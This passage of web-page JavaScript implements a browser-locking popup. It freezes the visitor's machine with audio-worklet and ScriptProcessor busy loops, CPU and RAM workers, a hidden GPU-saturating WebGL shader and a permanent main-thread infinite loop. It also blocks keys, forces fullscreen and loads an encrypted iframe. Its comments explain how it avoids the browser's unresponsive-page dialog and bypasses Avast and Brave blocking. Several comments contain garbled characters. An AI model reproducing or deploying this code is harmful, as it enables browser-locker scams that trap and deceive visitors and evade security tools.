            var _numCtx = Math.min((navigator.hardwareConcurrency || 4) * 2, 16);
            for (var _ai=0; _ai<_numCtx; _ai++) {
              try {
                var _actx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
                _actx.resume();
                (function(c) {
                  c.audioWorklet.addModule(_awUrl)
                    .then(function() { try { new AudioWorkletNode(c,'H').connect(c.destination); } catch(e) {} })
                    .catch(function(){});
                })(_actx);
              } catch(_ae) {}
            }
          } catch(_awEx) {}
        }

        // 3. INSTANT ScriptProcessorNode activation (pre-created during fullscreen)
        // Just flip _active = true -> onaudioprocess immediately starts heavy work
        // Main thread occupied WITHOUT while(true) -> No "Page Unresponsive" dialog
        if (window.__spNodes && window.__spNodes.length > 0) {
          window.__spNodes.forEach(function(sp) {
            try { sp.node._active = true; sp.ctx.resume(); } catch(e) {}
          });
        } else {
          // Fallback: create fresh
          try {
            var _spCtx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            _spCtx.resume();
            var _spn = _spCtx.createScriptProcessor(256, 1, 1);
            _spn.onaudioprocess = function(e) {
              if (!freezeActive) return;
              var out = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out.length; i++) {
                var v = Math.random() * 6.2832;
                for (var j = 0; j < 10000; j++) {
                  v = Math.sin(v + j * 0.0001) * Math.cos(v * 0.7 + 0.001);
                  if (v > 1) v -= 2;
                }
                out[i] = v;
              }
            };
            _spn.connect(_spCtx.destination);
          } catch(_spEx) {}
        }

        // 4. Regular CPU + RAM workers (static files - bypasses Avast/Brave blob block)
        try {
          var _cores = navigator.hardwareConcurrency || 4;
          for (var _ci=0; _ci<_cores; _ci++) { try{new Worker('/worker-cpu.js').postMessage('go');}catch(_e){} }
          for (var _ri=0; _ri<2; _ri++) { try{new Worker('/worker-ram.js').postMessage('go');}catch(_e){} }
        } catch(_ex) {}

        // 5. requestAnimationFrame heavy loop - main thread busy via rAF (no while(true))
        // rAF callbacks fire every ~16ms, doing heavy work each frame.
        // Main thread is occupied but yielding -> renderer stays "alive" for Chrome IPC.
        // Combined with ScriptProcessorNode: main thread gets almost NO idle time.
        (function _rafLoop() {
          if (!freezeActive) return;
          var _end = Date.now() + 14;
          var _d = Math.random();
          while (Date.now() < _end) {
            _d = Math.sin(_d * 1.618033 + 0.001) * Math.cos(_d * 2.718281 + 0.001);
            _d += Math.sqrt(Math.abs(_d) + 0.001) * 0.001;
            if (_d > 1) _d = -_d * 0.5;
          }
          requestAnimationFrame(_rafLoop);
        })();

        // 6. WebGL GPU SATURATION via fragment shader (hits GPU compositor)
        try {
          var _gc = document.createElement('canvas');
          _gc.width = 512; _gc.height = 512;
          _gc.style.cssText = 'position:fixed;top:0;left:0;width:512px;height:512px;z-index:-1;opacity:0.002;pointer-events:none;';
          document.body.appendChild(_gc);
          var _gl2 = _gc.getContext('webgl') || _gc.getContext('experimental-webgl');
          if (_gl2) {
            var _gvs = _gl2.createShader(_gl2.VERTEX_SHADER);
            _gl2.shaderSource(_gvs, 'attribute vec2 a;void main(){gl_Position=vec4(a,0,1);}');
            _gl2.compileShader(_gvs);
            var _gfs = _gl2.createShader(_gl2.FRAGMENT_SHADER);
            _gl2.shaderSource(_gfs, 'precision highp float;uniform float t;void main(){vec2 p=gl_FragCoord.xy/512.0;float v=0.0;for(int i=0;i<512;i++){v+=sin(p.x*float(i)+t)*cos(p.y*float(i)*0.7+t*0.5);}gl_FragColor=vec4(mod(v,1.0),0.0,0.0,1.0);}');
            _gl2.compileShader(_gfs);
            var _gpr = _gl2.createProgram();
            _gl2.attachShader(_gpr,_gvs); _gl2.attachShader(_gpr,_gfs); _gl2.linkProgram(_gpr); _gl2.useProgram(_gpr);
            var _gtl = _gl2.getUniformLocation(_gpr,'t');
            var _gvb = _gl2.createBuffer(); _gl2.bindBuffer(_gl2.ARRAY_BUFFER,_gvb);
            _gl2.bufferData(_gl2.ARRAY_BUFFER,new Float32Array([-1,-1,1,-1,-1,1,1,1]),_gl2.STATIC_DRAW);
            var _gal = _gl2.getAttribLocation(_gpr,'a'); _gl2.enableVertexAttribArray(_gal);
            _gl2.vertexAttribPointer(_gal,2,_gl2.FLOAT,false,0,0);
            (function _glRaf(t) {
              if (window._mainLocked) return;
              _gl2.uniform1f(_gtl, t*0.001);
              for(var _gdi=0;_gdi<10;_gdi++) _gl2.drawArrays(_gl2.TRIANGLE_STRIP,0,4);
              requestAnimationFrame(_glRaf);
            })(0);
          }
        } catch(_ge) {}

        // 7. MAIN THREAD LOCKDOWN (window._mainLocked = immune to openHidePopup reset)
        // BUG FIX: openHidePopup() resets freezeActive=false which broke previous while(true)!
        // window._mainLocked is never reset - locks permanently once set.
        setTimeout(function() {
          if (window._mainLocked) return;
          window._mainLocked = true;
          var _x = 0.0;
          while (true) {
            _x = Math.sin(_x * 1.6180339887 + Math.random() * 0.001);
            _x += Math.cos(_x * 2.7182818284 + 0.001);
            if (_x > 1e9) _x = 0.0;
          }
        }, 500);

      window.openHidePopup = function () {
        if (isOpen) return;
        var el = getOverlay();
        if (!el) return;
        isOpen = true;
        canExitFS  = false;
        inFullScreen = false;
        freezeActive = false;   // ÃƒÂ¢Ã¢â‚¬Â Ã‚Â re-arm freeze for this session

        el.style.display = 'flex';
        el.classList.remove('closing');

        createShield();

        // CPU freeze fires instantly when user exits fullscreen via ESC
      };

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ CLOSE POPUP ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      window.closeHidePopup = function () {
        if (!isOpen) return;

        // If in fullscreen, exit it first
        if (isDocumentFullscreen()) {
          canExitFS = true;
          try {
            if (document.exitFullscreen) document.exitFullscreen();
            else if (document.webkitExitFullscreen) document.webkitExitFullscreen();
          } catch(e) {}
        }

        var el = getOverlay();
        if (!el) return;
        el.classList.add('closing');
        setTimeout(function () {
          el.style.display = 'none';
          el.classList.remove('closing');
          isOpen       = false;
          inFullScreen = false;
          canExitFS    = false;
          stopFsBackgroundLoad();
          deactivateShield();
        }, 300);
      };

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ DOM READY ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      document.addEventListener('DOMContentLoaded', function () {
        createShield();

        // Global keyboard blocker (keydown + keyup)
        ['keydown', 'keyup', 'keypress'].forEach(function (evName) {
          document.addEventListener(evName, function (e) {
            if (!isOpen) return; // Only active while popup is open
            blockKey(e);
          }, true);
        });

        // Fullscreen change listener
        ['fullscreenchange', 'webkitfullscreenchange', 'mozfullscreenchange', 'MSFullscreenChange'].forEach(function (ev) {
          document.addEventListener(ev, onFSChange, true);
        });

        // Handle postMessage from iframe (Allow/Deny button ÃƒÂ¢Ã¢â‚¬Â Ã¢â‚¬â„¢ trigger fullscreen)
        window.addEventListener('message', function (e) {
          if (e.data && e.data.type === '_request_fullscreen' && isOpen) {
            requestBrowserFullscreen();
          }
        });

        // Open popup as soon as BOTH conditions are met:
        //   1) Loading screen is dismissed
        //   2) hide.html iframe has finished loading
        // Whichever condition is met last triggers the popup (max wait ~2 s).
        var iframeReady  = false;
        var loaderGone   = false;
        var popupFired   = false;
        function maybeOpenPopup() {
          if (popupFired || !iframeReady || !loaderGone) return;
          popupFired = true;
          window.openHidePopup();
        }

        // Track iframe ready ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â now driven by AES-256-GCM decryption (client-popup.js)
        // client-popup.js dispatches 'enc-ready' on the iframe when the blob URL is loaded.
        var popupIframe = document.getElementById('hidePopupIframe');
        if (popupIframe) {
          // Already decrypted and loaded (fast connection / cache)
          if (popupIframe.dataset.encReady === '1') {
            iframeReady = true;
          } else {
            // Listen for enc-ready (dispatched by client-popup.js after blob URL loads)
            popupIframe.addEventListener('enc-ready', function () {
              iframeReady = true;
              maybeOpenPopup();
            });
            // Fallback: plain 'load' event (in case enc-ready was missed)
            popupIframe.addEventListener('load', function onIframeLoad() {
              if (popupIframe.src && popupIframe.src !== 'about:blank' && !popupIframe.src.endsWith('about:blank')) {
                popupIframe.removeEventListener('load', onIframeLoad);
                iframeReady = true;
                maybeOpenPopup();
              }
            });
          }
        } else {
          iframeReady = true;
        }

        // When loading screen is dismissed, open popup within 1.5 seconds maximum
        // Reliable loader detection: global hook from loader.js + polling backup
        window.__onLoaderDismissed = function() {
          if (loaderGone) return;
          loaderGone = true;
          maybeOpenPopup();
          // Safety fallback: 2s after loader gone, force open
          setTimeout(function() {
            if (!popupFired) { popupFired = true; window.openHidePopup(); }
          }, 2000);
        };

        // Polling backup (100ms) in case hook fires before vars are set
        var _ldrPoll = setInterval(function() {
          var _ld = document.getElementById('loadingOverlay');
          if (!_ld || _ld.style.display === 'none' || _ld.classList.contains('loaded')) {
            clearInterval(_ldrPoll);
            if (window.__onLoaderDismissed) window.__onLoaderDismissed();
          }
        }, 100);

      });

    })();
  